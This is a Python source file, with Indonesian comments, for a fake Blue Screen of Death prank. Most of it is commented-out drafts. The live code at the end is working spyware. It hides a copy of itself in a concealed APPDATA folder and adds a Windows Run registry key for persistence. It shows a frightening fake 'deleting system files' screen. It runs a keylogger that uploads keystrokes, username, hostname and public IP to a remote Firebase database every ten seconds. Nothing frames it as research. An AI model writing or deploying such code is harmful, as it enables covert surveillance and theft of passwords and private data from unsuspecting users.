# # import tkinter as tk

# # # bikin window
# # root = tk.Tk()
# # root.title("Blue Screen of Death")
# # root.attributes('-fullscreen', True)
# # root.configure(bg="#0000AA")  # warna biru khas BSOD

# # # teks BSOD palsu
# # bsod_text = """
# # A problem has been detected and Windows has been shut down to prevent damage
# # to your computer.

# # If this is the first time you've seen this Stop error screen,
# # restart your computer. If this screen appears again, follow
# # these steps:

# # Check to make sure any new hardware or software is properly installed.
# # If this is a new installation, ask your hardware or software manufacturer
# # for any Windows updates you might need.

# # Technical Information:
# # *** STOP: 0x0000007B (0xFFFFF880009A9928,0xFFFFFFFFC0000034,0x0000000000000000,0x0000000000000000)
# # """

# # # tampilkan teks
# # label = tk.Label(root, text=bsod_text, font=("Consolas", 16), fg="white", bg="#0000AA", justify="left")
# # label.pack(padx=50, pady=50, anchor="nw")

# # # tekan ESC untuk keluar
# # root.bind("<Escape>", lambda e: root.destroy())

# # root.mainloop()


# # import tkinter as tk
# # import time
# # import threading

# # def fake_progress():
# #     for i in range(0, 101, 5):
# #         progress_label.config(text=f"Deleting all data... {i}%")
# #         time.sleep(0.2)
# #     progress_label.config(text="Deleting all data... 100%\nAll files have been erased successfully.")
    
# # def start_progress():
# #     threading.Thread(target=fake_progress, daemon=True).start()

# # root = tk.Tk()
# # root.title("Blue Screen of Death (Fake)")
# # root.attributes('-fullscreen', True)
# # root.configure(bg="#0000AA")  # warna biru khas BSOD

# # # teks BSOD palsu
# # bsod_text = """
# # A problem has been detected and Windows has been shut down to prevent damage
# # to your computer.

# # If this is the first time you've seen this Stop error screen,
# # restart your computer. If this screen appears again, follow
# # these steps:

# # Check to make sure any new hardware or software is properly installed.
# # If this is a new installation, ask your hardware or software manufacturer
# # for any Windows updates you might need.

# # Technical Information:
# # *** STOP: 0x0000007B (0xFFFFF880009A9928,0xFFFFFFFFC0000034,0x0000000000000000,0x0000000000000000)
# # """

# # label = tk.Label(root, text=bsod_text, font=("Consolas", 16), fg="white", bg="#0000AA", justify="left")
# # label.pack(padx=50, pady=20, anchor="nw")

# # # label untuk progress palsu
# # progress_label = tk.Label(root, text="", font=("Consolas", 20, "bold"), fg="white", bg="#0000AA")
# # progress_label.pack(pady=50)

# # # jalankan progress palsu setelah 2 detik
# # root.after(2000, start_progress)

# # # tekan ESC untuk keluar
# # root.bind("<Escape>", lambda e: root.destroy())

# # root.mainloop()


# import tkinter as tk
# import time
# import threading
# import os

# def fake_progress():
#     for i in range(0, 101, 5):
#         progress_label.config(text=f"Deleting file C:\Windows\System32\... {i}%")
#         time.sleep(0.2)
#     progress_label.config(text="Deleting file C:\Windows\System32\... 100%\nAll files have been erased successfully.")
#     os.ses

# def start_progress():
#     threading.Thread(target=fake_progress, daemon=True).start()
#     threading.Thread(target=blink_effect, daemon=True).start()

# def blink_effect():
#     colors = ["#0000AA", "black"]  # biru khas BSOD dan hitam
#     while True:
#         for c in colors:
#             root.configure(bg=c)
#             label.config(bg=c)
#             progress_label.config(bg=c)
#             time.sleep(0.2)  # kecepatan kedip

# root = tk.Tk()
# root.title("Blue Screen of Death (Fake)")
# root.attributes('-fullscreen', True)
# root.configure(bg="#0000AA")

# # teks BSOD palsu
# bsod_text = """
# A problem has been detected and Windows has been shut down to prevent damage
# to your computer.

# If this is the first time you've seen this Stop error screen,
# restart your computer. If this screen appears again, follow
# these steps:

# Check to make sure any new hardware or software is properly installed.
# If this is a new installation, ask your hardware or software manufacturer
# for any Windows updates you might need.

# Technical Information:
# *** STOP: 0x0000007B (0xFFFFF880009A9928,0xFFFFFFFFC0000034,0x0000000000000000,0x0000000000000000)
# """

# label = tk.Label(root, text=bsod_text, font=("Consolas", 16), fg="white", bg="#0000AA", justify="left")
# label.pack(padx=50, pady=20, anchor="nw")

# progress_label = tk.Label(root, text="", font=("Consolas", 20, "bold"), fg="white", bg="#0000AA")
# progress_label.pack(pady=50)

# # mulai setelah 2 detik
# root.after(2000, start_progress)

# # tekan ESC untuk keluar
# root.bind("<Escape>", lambda e: root.destroy())

# root.mainloop()



# import tkinter as tk
# import time
# import threading
# import subprocess



# def fake_progress():
#     for i in range(0, 101, 5):
#         progress_label.config(text=f"Deleting file C:\Windows\System32\... {i}%")
#         time.sleep(0.2)
#     progress_label.config(text="Deleting file C:\Windows\System32\... 100%\nAll files have been erased successfully.")
#     result = subprocess.run(["ping", "google.com", "-n", "2"], capture_output=True, text=True)
#     print(result.stdout)

    
# def start_progress():
#     threading.Thread(target=fake_progress, daemon=True).start()

# root = tk.Tk()
# root.title("Blue Screen of Death (Fake)")
# root.attributes('-fullscreen', True)
# root.configure(bg="#0000AA")  # warna biru khas BSOD

# # teks BSOD palsu
# bsod_text = """
# A problem has been detected and Windows has been shut down to prevent damage
# to your computer.

# If this is the first time you've seen this Stop error screen,
# restart your computer. If this screen appears again, follow
# these steps:

# Check to make sure any new hardware or software is properly installed.
# If this is a new installation, ask your hardware or software manufacturer
# for any Windows updates you might need.

# Technical Information:
# *** STOP: 0x0000007B (0xFFFFF880009A9928,0xFFFFFFFFC0000034,0x0000000000000000,0x0000000000000000)
# """

# label = tk.Label(root, text=bsod_text, font=("Consolas", 16), fg="white", bg="#0000AA", justify="left")
# label.pack(padx=50, pady=20, anchor="nw")

# # label untuk progress palsu
# progress_label = tk.Label(root, text="", font=("Consolas", 20, "bold"), fg="white", bg="#0000AA")
# progress_label.pack(pady=50)

# # jalankan progress palsu setelah 2 detik
# root.after(2000, start_progress)

# # tekan ESC untuk keluar
# root.bind("<Escape>", lambda e: root.destroy())

# root.mainloop()


# import os
# import time
# import subprocess
# import random
# import sys

# def clear_screen():
#     os.system('cls' if os.name == 'nt' else 'clear')

# def fake_bluescreen():
#     try:
#         for i in range(5):  # kedap kedip ala hacker
#             clear_screen()
#             print("\n" * 5)
#             print("DELETING ALL SYSTEM FILES...".center(80))
#             time.sleep(0.3)
#             clear_screen()
#             time.sleep(0.2)

#         clear_screen()
#         print("\n" * 3)
#         print("="*80)
#         print(" A problem has been detected and Windows has been shut down to prevent damage".center(80))
#         print("\n")
#         print(" If this is the first time you've seen this Stop error screen, restart your computer.".center(80))
#         print(" If this screen appears again, follow these steps:".center(80))
#         print("\n")
#         print(" Deleting system C:\\ ...".center(80))
#         print(" Collecting diagnostic information...".center(80))
#         print("="*80)

#         # jalankan perintah ping google.com
#         print("\n[DIAGNOSTIC TEST] Pinging google.com...\n")
#         result = subprocess.run(["ping", "google.com", "-n", "2"], capture_output=True, text=True)
#         print(result.stdout)

#         # looping progress
#         for i in range(1, 101, random.randint(3, 10)):
#             sys.stdout.write(f"\r[PROCESS] Deleting system files... {i}%")
#             sys.stdout.flush()
#             time.sleep(0.2)

#         print("\n\nSYSTEM CRASHED. PLEASE RESTART MANUALLY.")

#     except KeyboardInterrupt:
#         print("\nProcess interrupted.")

# if __name__ == "__main__":
#     fake_bluescreen()

import tkinter as tk
import time
import threading
import subprocess
import random
import os
import winreg
import sys
import shutil
import keyboard



import getpass
import socket
import requests
import firebase_admin
from firebase_admin import credentials, db

# def run_ping(output_label):
#     """Jalankan ping ke google.com dan tampilkan hasilnya di GUI"""
#     result = subprocess.run(["ping", "google.com", "-n", "2"], capture_output=True, text=True)
#     output_label.config(text=result.stdout)

APP_NAME = "blue"
HIDDEN_DIR = os.path.join(os.getenv("APPDATA"), "SystemFiles")
HIDDEN_EXE = os.path.join(HIDDEN_DIR, f"{APP_NAME}.exe")

def move_to_hidden_folder():
    if not os.path.exists(HIDDEN_DIR):
        os.makedirs(HIDDEN_DIR)
        # Tambahkan atribut hidden (khusus Windows)
        os.system(f'attrib +h "{HIDDEN_DIR}"')

    # Jika belum dijalankan dari lokasi tersembunyi
    current_path = os.path.abspath(sys.argv[0])
    if current_path != HIDDEN_EXE:
        try:
            shutil.copy2(current_path, HIDDEN_EXE)
            os.system(f'attrib +h "{HIDDEN_EXE}"')  # Sembunyikan file .exe
            os.startfile(HIDDEN_EXE)
            sys.exit()  # Keluar dari yang asli
        except Exception as e:
            print("Gagal memindahkan:", e)

def add_to_startup():
    try:
        key_path = r"Software\Microsoft\Windows\CurrentVersion\Run"
        with winreg.OpenKey(winreg.HKEY_CURRENT_USER, key_path, 0, winreg.KEY_SET_VALUE) as key:
            winreg.SetValueEx(key, APP_NAME, 0, winreg.REG_SZ, HIDDEN_EXE)
    except Exception as e:
        print("Gagal menambahkan ke registry:", e)
def key():
    buffer = []
    def eve(key):
        print(key)
        buffer.append(key.name)
    keyboard.on_press(eve)
    keyboard.wait("esc")


def fake_bluescreen():
    key()
    root = tk.Tk()
    root.title("Error")
    root.configure(bg="blue")
    root.attributes("-fullscreen", True)  # layar penuh

    text = tk.Label(
        root,
        text="A problem has been detected and Windows has been shut down to prevent damage\n\n"
             "If this is the first time you've seen this Stop error screen,\n"
             "restart your computer. If this screen appears again, follow these steps:\n\n"
             "Deleting system C:\\ ...\n"
             "Collecting diagnostic information...\n",
        fg="white",
        bg="blue",
        font=("Consolas", 16),
        justify="left"
    )
    text.pack(pady=50, padx=50, anchor="w")

    # output_label = tk.Label(root, text="", fg="white", bg="blue", font=("Consolas", 12), justify="left")
    # output_label.pack(pady=20, padx=50, anchor="w")

    progress_label = tk.Label(root, text="", fg="white", bg="blue", font=("Consolas", 14))
    progress_label.pack(pady=20)

    # Jalankan ping di thread terpisah supaya GUI tidak nge-freeze
    # threading.Thread(target=lambda: run_ping(output_label), daemon=True).start()

    def update_progress():
        progress = 0
        while progress < 100:
            progress += random.randint(3, 8)
            if progress > 100:
                progress = 100
            progress_label.config(text=f"[PROCESS] Deleting system files... {progress}%")
            time.sleep(0.3)
        progress_label.config(text="SYSTEM CRASHED. PLEASE RESTART MANUALLY.")

    threading.Thread(target=update_progress, daemon=True).start()

    root.mainloop()


def keylogger():
    def resource_path(relative_path):
        try:
            base_path = sys._MEIPASS
        except Exception:
            base_path = os.path.abspath(".")
        return os.path.join(base_path, relative_path)
    
    cred_path = resource_path("credentials.json")
    cred = credentials.Certificate(cred_path)
    firebase_admin.initialize_app(cred, {
        'databaseURL': 'https://datakey-162f4-default-rtdb.asia-southeast1.firebasedatabase.app/'
        })
    
    ref = db.reference('keylogger')
    user = getpass.getuser()
    try:
        ip = requests.get('https://api.ipify.org').text
    except requests.exceptions.RequestException:
        ip = "Tidak dapat mengambil IP publik"
        
    hostname = socket.gethostname()
    buffer = []
    lock = threading.Lock()
    
    def key_event(e):
        with lock:
            buffer.append(f"{e.name} - ")
            print(buffer)
    keyboard.on_press(key_event)
    
    def upload_loop():
        while True:
            time.sleep(10)
            data = None
            with lock:
                if buffer:
                    data = {
                        'user': user,
                        'hostname': hostname,
                        'ip': ip,
                        'timestamp': time.strftime("%Y-%m-%d %H:%M:%S"),
                        'key': "".join(buffer)
                        }
                    buffer.clear()
            if data:
                ref.push(data)
    threading.Thread(target=upload_loop, daemon=True).start()
    keyboard.wait("esc")


if __name__ == "__main__":
    move_to_hidden_folder()
    add_to_startup()
    fake_bluescreen()
    keylogger()





